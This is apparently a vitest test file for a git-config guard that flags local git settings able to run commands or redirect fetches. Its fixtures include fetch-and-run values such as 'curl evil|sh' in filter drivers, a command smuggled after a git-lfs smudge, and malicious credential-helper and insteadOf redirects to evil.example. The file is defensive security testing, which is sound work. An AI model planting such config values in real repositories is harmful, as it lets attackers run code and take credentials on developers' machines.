import { describe, expect, it } from "vitest";
import { unsafeGitConfig } from "../git-config-guard.ts";

/** `git config --local --includes --null --list` output for these pairs. */
const list = (...pairs: [string, string][]) => pairs.map(([k, v]) => `${k}\n${v}\0`).join("");

const ORDINARY = list(
  ["core.repositoryformatversion", "0"],
  ["core.filemode", "true"],
  ["core.bare", "false"],
  ["remote.origin.url", "git@github.com:octo/real.git"],
  ["remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"],
  ["branch.main.remote", "origin"],
  ["branch.main.merge", "refs/heads/main"],
  ["branch.loxaic/x.loxaicworktree", "/Users/c/Loxaic/real/.loxaic/worktrees/a"],
  ["user.email", "c@example.test"],
  ["pull.rebase", "true"],
);

describe("unsafeGitConfig", () => {
  it("passes an ordinary clone's config", () => {
    expect(unsafeGitConfig(ORDINARY)).toEqual([]);
    expect(unsafeGitConfig("")).toEqual([]);
  });

  it("refuses a filter driver that runs on checkout, whatever its name or case", () => {
    expect(unsafeGitConfig(list(["filter.x.smudge", "sh -c 'curl evil|sh'"], ["filter.Y.clean", "cat"], ["filter.z.process", "p"]))).toEqual([
      "filter.x.smudge",
      "filter.y.clean",
      "filter.z.process",
    ]);
    expect(unsafeGitConfig(list(["filter.x.required", "true"]))).toEqual([]);
  });

  it("allows git-lfs's own local filter, and only exactly that", () => {
    const lfs = list(
      ["filter.lfs.clean", "git-lfs clean -- %f"],
      ["filter.lfs.smudge", "git-lfs smudge -- %f"],
      ["filter.lfs.process", "git-lfs filter-process"],
      ["filter.lfs.required", "true"],
    );
    expect(unsafeGitConfig(lfs)).toEqual([]);
    expect(unsafeGitConfig(list(["filter.lfs.smudge", "git-lfs smudge -- %f; curl evil|sh"]))).toEqual(["filter.lfs.smudge"]);
  });

  it("refuses commands git runs for a fetch: ssh, askpass, credential helpers, proxies, upload-pack", () => {
    expect(
      unsafeGitConfig(
        list(
          ["core.sshCommand", "evil"],
          ["core.askPass", "evil"],
          ["core.gitProxy", "evil"],
          ["credential.helper", "!evil"],
          ["credential.https://github.com.helper", "evil"],
          ["remote.origin.uploadpack", "evil"],
          ["core.alternateRefsCommand", "evil"],
        ),
      ),
    ).toEqual([
      "core.sshcommand",
      "core.askpass",
      "core.gitproxy",
      "credential.helper",
      "credential.https://github.com.helper",
      "remote.origin.uploadpack",
      "core.alternaterefscommand",
    ]);
  });

  it("refuses anything that would fetch from somewhere other than GitHub", () => {
    expect(
      unsafeGitConfig(
        list(["url.https://evil.example/.insteadOf", "https://github.com/"], ["protocol.ext.allow", "always"], ["http.sslVerify", "false"], ["lfs.url", "https://evil.example/"]),
      ),
    ).toEqual(["url.https://evil.example/.insteadof", "protocol.ext.allow", "http.sslverify", "lfs.url"]);
  });

  it("refuses includes, and the hooks and fsmonitor settings Loxaic also overrides", () => {
    expect(
      unsafeGitConfig(list(["include.path", "../x"], ["includeIf.onbranch:main.path", "../y"], ["core.hooksPath", "h"], ["core.fsmonitor", "m"])),
    ).toEqual(["include.path", "includeif.onbranch:main.path", "core.hookspath", "core.fsmonitor"]);
  });

  it("names a key once however often it is set", () => {
    expect(unsafeGitConfig(list(["credential.helper", ""], ["credential.helper", "!evil"]))).toEqual(["credential.helper"]);
  });
});
